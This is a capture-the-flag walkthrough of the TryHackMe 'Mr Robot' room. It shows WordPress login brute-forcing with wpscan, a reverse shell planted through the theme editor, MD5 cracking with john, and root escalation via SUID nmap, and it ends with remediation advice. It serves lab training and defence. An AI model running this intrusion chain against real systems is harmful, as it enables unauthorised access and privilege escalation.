# TryHackMe: Mr Robot CTF

| Field | Details |
|---|---|
| **Platform** | [TryHackMe](https://tryhackme.com/room/mrrobot) |
| **Author** | obskurus ([tryhackme.com/p/obskurus](https://tryhackme.com/p/obskurus)) |
| **Difficulty** | Medium |
| **OS** | Linux |
| **Topics** | Web Enumeration, WordPress Exploitation, Dictionary Deduplication, Hash Cracking, SUID `nmap` |
| **Tools** | `nmap`, `wpscan`, `curl`, `john`, `netcat` |

---

## Table of Contents
1. [Reconnaissance](#1-reconnaissance)
2. [Key 1 & Wordlist Discovery (`robots.txt`)](#2-key-1--wordlist-discovery-robotstxt)
3. [WordPress Enumeration & Brute-Force (`wpscan`)](#3-wordpress-enumeration--brute-force-wpscan)
4. [Initial Foothold via WordPress Theme Editor](#4-initial-foothold-via-wordpress-theme-editor)
5. [Lateral Movement (`daemon` → `robot`) & Key 2](#5-lateral-movement-daemon--robot--key-2)
6. [Privilege Escalation (SUID `nmap`) & Key 3](#6-privilege-escalation-suid-nmap--key-3)
7. [Remediation & Defensive Notes](#7-remediation--defensive-notes)

---

## 1. Reconnaissance

Start with a service and script scan against `<TARGET_IP>`:

```bash
nmap -sC -sV -T4 -oN mrrobot.nmap <TARGET_IP>
```

### Discovered Services

| Port | State | Service | Notes |
|---|---|---|---|
| `22/tcp` | Closed | SSH | Not accessible externally |
| `80/tcp` | Open | HTTP | Interactive Mr. Robot terminal web interface |
| `443/tcp` | Open | HTTPS | Same web application over TLS |

---

## 2. Key 1 & Wordlist Discovery (`robots.txt`)

Inspecting `http://<TARGET_IP>/robots.txt` reveals two critical files:

```text
User-agent: *
fsocity.dic
key-1-of-3.txt
```

1. Retrieve **Key 1**:
   ```bash
   curl -s http://<TARGET_IP>/key-1-of-3.txt
   ```
   ```text
   [Redacted: key-1-of-3.txt]
   ```

2. Download `fsocity.dic` and deduplicate it to dramatically speed up brute-forcing:
   ```bash
   wget http://<TARGET_IP>/fsocity.dic
   sort -u fsocity.dic -o fsocity_sorted.dic
   ```

---

## 3. WordPress Enumeration & Brute-Force (`wpscan`)

Directory enumeration (e.g., `gobuster`) reveals `/wp-login.php`, confirming a **WordPress** installation. Enumerate valid usernames with `wpscan`:

```bash
wpscan --url http://<TARGET_IP> --enumerate u
```

`wpscan` identifies the username **`elliot`**. Run a password attack against `elliot` using the deduplicated `fsocity_sorted.dic` wordlist:

```bash
wpscan --url http://<TARGET_IP> --username elliot --passwords fsocity_sorted.dic
```

Once valid credentials for `elliot` are recovered, authenticate at `http://<TARGET_IP>/wp-login.php`.

---

## 4. Initial Foothold via WordPress Theme Editor

With administrative access to the WordPress dashboard:

1. Navigate to **Appearance → Theme Editor** and select an editable template file such as **`404.php`**.
2. Replace its contents with a PHP reverse shell (setting `$ip` to `<YOUR_TUN0_IP>` and `$port` to `4444`) and click **Update File**.
3. Start a local Netcat listener:

```bash
nc -lvnp 4444
```

4. Trigger the modified template in a browser or with `curl`:

```bash
curl http://<TARGET_IP>/wp-content/themes/twentyfifteen/404.php
```

A shell connects back as the **`daemon`** user. Stabilize it with Python PTY:

```bash
python -c 'import pty; pty.spawn("/bin/bash")'
```

---

## 5. Lateral Movement (`daemon` → `robot`) & Key 2

Inspect `/home/robot`:

```bash
ls -la /home/robot
```

You will find two files:
- `key-2-of-3.txt` (readable only by `robot`)
- `password.encrypted` (world-readable MD5 hash)

Copy the hash from `password.encrypted` into `robot.hash` and crack it using `john` with `fsocity_sorted.dic`:

```bash
cat /home/robot/password.encrypted
john --format=Raw-MD5 --wordlist=fsocity_sorted.dic robot.hash
```

Switch to the `robot` account using the recovered password and read **Key 2**:

```bash
su robot
cat /home/robot/key-2-of-3.txt
```

```text
[Redacted: key-2-of-3.txt]
```

---

## 6. Privilege Escalation (SUID `nmap`) & Key 3

Search for binaries with the SUID bit set:

```bash
find / -perm -u=s -type f 2>/dev/null
```

Among the results is **`/usr/local/bin/nmap`**. Older versions of `nmap` support `--interactive` mode, which allows escaping to a shell—inheriting `root` privileges because of the SUID bit:

```bash
nmap --interactive
nmap> !sh
id
# uid=1002(robot) gid=1002(robot) euid=0(root) ...
```

Read **Key 3** from `/root`:

```bash
cat /root/key-3-of-3.txt
```

```text
[Redacted: key-3-of-3.txt]
```

---

## 7. Remediation & Defensive Notes

* **Remove Sensitive Artifacts from Web Roots:** Never host internal wordlists (`fsocity.dic`) or sensitive files alongside `robots.txt`—`robots.txt` is advisory only and acts as a roadmap for attackers.
* **Harden WordPress:** Enforce MFA and rate-limiting on `/wp-login.php`, disable the built-in Theme/Plugin Editor (`define('DISALLOW_FILE_EDIT', true);` in `wp-config.php`), and follow least-privilege account separation.
* **Never Store Crackable Hashes in Readable Files:** Remove `password.encrypted` and migrate to strong, salted password hashing (`bcrypt`/`Argon2`).
* **Audit SUID & Legacy Binaries:** Keep tools like `nmap` updated (modern versions removed `--interactive`) and strip unnecessary SUID bits from system utilities.
